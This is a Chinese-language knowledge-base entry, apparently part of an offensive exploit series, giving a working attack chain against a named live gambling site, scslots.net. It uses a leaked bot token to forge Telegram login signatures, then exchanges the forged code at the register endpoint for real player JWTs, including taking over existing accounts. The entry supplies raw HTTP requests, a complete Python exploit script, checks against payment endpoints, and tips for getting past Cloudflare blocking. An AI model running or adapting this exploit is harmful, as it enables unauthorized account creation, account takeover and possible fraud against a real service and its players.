# scslots.net：伪 tripartiteCode → /api/web/register → 真实玩家 JWT

> 本条是 **kb 1339（EaglePOP tripartLogin Telegram 签名伪造）的续接**。
> 1339 中「已知未打通：票据兑换成会话」一节已被本条推翻：不需要 tripartValidLogin / tripartInfo /
> tripartConvertAccount（那些都 502 Missing parameters），直接用 **/api/web/register** 即可换出 JWT。

## 一句话
玩家端 register 只认 `tripartiteCode`，不再做验证码/邮箱/手机核验；补上租户头即建号并下发玩家 JWT。
`tripartiteCode` 可由 hall/platform 泄露的 botToken 离线伪造 → 认证绕过升级为可用的真实玩家会话。

## 前置条件
1. 目标为 EaglePOP 同套白标（`/api/web/**`），`POST /api/web/hall/platform` 匿名可取。
2. 已从其 `data.domainConfig.botToken`（scslots.net 为客服 bot `scslot_support_bot`，botId 9045417888）
   伪造出合法 `tripartLogin` 签名，拿到 `{"code":0,"data":{"tripartiteCode":"..."}}`。
   算法：`secret = SHA256(botToken).digest()`；`hash = HMAC_SHA256(data_check_string, secret).hexdigest()`，
   `data_check_string` 按 key 字典序、`\n` 连接、排除 hash，字段与 loginInfo 完全一致。详见 kb 1339。
3. 租户上下文头（**缺一不可**，这是本步最容易踩的坑）：
   ```
   token:                <空字符串也要带上>
   tid:                  10
   channel:              61001
   areaCode:             US
   language:             en
   flinkServerRegion:    US
   ```
   这四个值（tid/channel/areaCode/flinkServerRegion）本身就从 hall/platform 响应里来
   （`data.tid` / `data.channelId`），areaCode/language/region 按站点面向地区填，US 站填 US。
4. 出口能直连目标；本机挂系统代理时 curl 加 `--noproxy '*'`、python 关闭代理环境变量。

## 完整复现

### 1) 注册（核心一步）
```http
POST /api/web/register HTTP/1.1
Host: scslots.net
Content-Type: application/json
token:
tid: 10
channel: 61001
areaCode: US
language: en
flinkServerRegion: US

{"areaCode":"US","password":"<强密码>","mobileArea":"+1","state":"CA","birthday":"1990-01-01","tripartiteCode":"<tripartiteCode>","type":"telegram"}
```
成功回显（HTTP 200）：
```json
{"code":0,"data":{"isNewRegister":true,"id":110000438,"accountType":"telegram","tid":10,
 "channel":61001,"username":"User115uzAmN","token":"eyJ0eXAiOiJKV1QiLCJhbGciOiJIUzI1NiJ9..."}}
```
- `isNewRegister=true` 为新号；若用已被绑定的 tripartiteCode 则直接是既有账号会话（接管）。
- 同一 code 可对应用户自行设置的密码；`areaCode/state/birthday/mobileArea` 均不做真实性校验。

### 2) 验证会话真实可用
```http
POST /api/web/pay/checkExchangeBefore      (token: <JWT> + 上述全部租户头, body {})
→ {"code":0,"data":{"bindEmail":false,"bindPhone":false,"verifyType":0,"withdrawalVerify":false}}

POST /api/web/pay/listWithdrawals          (同上)
→ {"code":0,"data":{"records":[],"total":0}}
```
`code=0` 即 JWT 被支付面接受，说明拿到的是功能完整的玩家登录态，而不是只有注册接口认的假票。

### 3) 阴性对照（必做，否则 200 无法归因）
去掉任意一个租户头（或全不带）重发注册：
```json
{"code":500,"message":"Service abnormality"}
```
说明租户头是服务端必需上下文；500 不是签名失败也不是风控，别误判成「code 无效」。

## 脚本
```python
#!/usr/bin/env python3
# -*- coding: utf-8 -*-
"""scslots.net /api/web/register 免验证码注册 → 玩家 JWT
前置: 已用 hall/platform 泄露的 botToken 伪造 tripartLogin 拿到 tripartiteCode（见 kb 1339）。
用法: python3 scslots_register_mint.py --base https://scslots.net --code <tripartiteCode>
"""
import argparse, json, random, string, sys, urllib.request

UA = ("Mozilla/5.0 (Windows NT 10.0; Win64; x64) AppleWebKit/537.36 "
      "(KHTML, like Gecko) Chrome/130.0.0.0 Safari/537.36")

def headers(tid, channel, token=""):
    return {
        "Content-Type": "application/json",
        "Accept": "application/json",
        "User-Agent": UA,
        "token": token,              # 空字符串也必须发
        "tid": str(tid),
        "channel": str(channel),
        "areaCode": "US",
        "language": "en",
        "flinkServerRegion": "US",
    }

def post(base, path, payload, hdr, timeout=25):
    req = urllib.request.Request(base.rstrip("/") + path,
                                 data=json.dumps(payload).encode(),
                                 headers=hdr, method="POST")
    with urllib.request.urlopen(req, timeout=timeout) as r:
        return r.status, r.read().decode("utf-8", "replace")

def main():
    ap = argparse.ArgumentParser()
    ap.add_argument("--base", default="https://scslots.net")
    ap.add_argument("--tid", default="10")
    ap.add_argument("--channel", default="61001")
    ap.add_argument("--code", required=True, help="tripartiteCode")
    ap.add_argument("--password", default=None, help="默认随机强密码")
    ap.add_argument("--proxy-off", action="store_true", help="强制直连(清代理)")
    a = ap.parse_args()
    if a.proxy_off:
        urllib.request.install_opener(urllib.request.build_opener(
            urllib.request.ProxyHandler({})))

    pwd = a.password or ("Pr0be!" + "".join(random.choices(string.ascii_letters + string.digits, k=8)) + "Az")
    body = {"areaCode": "US", "password": pwd, "mobileArea": "+1", "state": "CA",
            "birthday": "1990-01-01", "tripartiteCode": a.code, "type": "telegram"}
    try:
        st, raw = post(a.base, "/api/web/register", body, headers(a.tid, a.channel))
    except Exception as e:
        print("[-] register failed: %r" % (e,)); return 1
    print("[*] HTTP %s\n%s" % (st, raw))
    try:
        j = json.loads(raw)
    except Exception:
        return 1
    if j.get("code") != 0:
        print("[-] 判失败：code=%s msg=%s" % (j.get("code"), j.get("message")))
        return 1
    d = j.get("data") or {}
    jwt = d.get("token")
    print("[+] id=%s username=%s isNewRegister=%s" % (d.get("id"), d.get("username"), d.get("isNewRegister")))
    print("[+] JWT=%s..." % (jwt[:40] if jwt else None))

    # 会话自检
    for path, pl in (("/api/web/pay/checkExchangeBefore", {}),
                     ("/api/web/pay/listWithdrawals", {})):
        try:
            st, raw = post(a.base, path, pl, headers(a.tid, a.channel, jwt or ""))
            print("[*] %s -> HTTP %s %s" % (path, st, raw[:200]))
        except Exception as e:
            print("[-] %s -> %r" % (path, e))
    return 0

if __name__ == "__main__":
    sys.exit(main())
```

## 判据汇总
| 现象 | 结论 |
|---|---|
| HTTP200 `code=0` + `data.token`(JWT) | 免验证码注册成功，拿到真实玩家会话 |
| `isNewRegister=true` | 该 Telegram 身份未建过号，本请求顺带建号 |
| `isNewRegister=false`（用已绑定 code 时） | 直接取得既有账号会话（接管） |
| `/api/web/pay/*` `code=0` | JWT 被支付面接受，登录态真实可用 |
| `code=500 "Service abnormality"` | 缺租户头（token/tid/channel/areaCode/language/flinkServerRegion） |
| `tripartLogin` 回 10041018 | 签名失败：token 与 domain 不配对 / dcs 拼接错（回 kb 1339） |

## 边界与阴性（本轮实测/推断）
- **merchantTelegramLogin 不适用**：商户端/后台的 Telegram 登录用的是另一套 bot 密钥，
  从 hall/platform 泄露的客服 bot token 无法伪造（返回验签失败）。
- register 只在玩家端 `/api/web/**`；把它当成后台登录/商户入网入口会白费时间。
- 本轮只验证到「真实玩家会话 + 支付只读接口 code=0」，**未验证**提现/代付实际下发与到账，
  不要把本条的「成功」表述成「资金已到账」。
- 同平台其他租户要重新取该租户的 tid/channelId 与 botToken，两头都要换，不能复用 10/61001。

## 失败时的常见原因
- 少带/拼错任一租户头 → 500 Service abnormality（最常见，先查这个）。
- tripartiteCode 过期、或用别租户/tid 的 code → 注册报错；code 与 tid/channel 必须同租户。
- 密码不满足复杂度（长度/大小写/数字/符号），部分站点返 500 或 code 非 0。
- 本机 mitmproxy/系统代理改写出站 → curl `--noproxy '*'`，python 显式清 ProxyHandler。
- Cloudflare JS challenge / 1020 → 换浏览器 UA、`--http1.1`、换出口 IP。
